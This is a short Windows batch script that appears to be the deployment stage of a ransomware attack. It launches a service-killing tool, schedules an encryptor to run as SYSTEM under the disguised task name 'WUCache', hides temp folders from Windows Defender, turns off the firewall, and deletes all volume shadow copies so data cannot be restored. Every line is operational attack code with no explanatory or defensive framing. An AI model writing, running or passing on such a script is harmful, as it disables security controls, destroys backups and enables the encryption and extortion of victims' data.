@echo off
"cmd.exe" /C cmd /c start /b C:\Windows\temp\e\systemkiller.exe once --kill-svc & schtasks /create /f /ru SYSTEM /tn WUCache /sc once /st 07:37 /tr "C:\Windows\Temp\e\encryptor.exe -em full -l C:\Windows\Temp\e\run.log -n true -w true -sd true -t 1468"
"powershell" -WindowStyle Hidden -NonInteractive -NoProfile -Command "Add-MpPreference -ExclusionPath \"$env:TEMP\";Add-MpPreference -ExclusionPath 'C:\Windows\Temp\e'"
netsh advfirewall set allprofiles state off
cmd /C vssadmin.exe Delete Shadows /All /Quiet
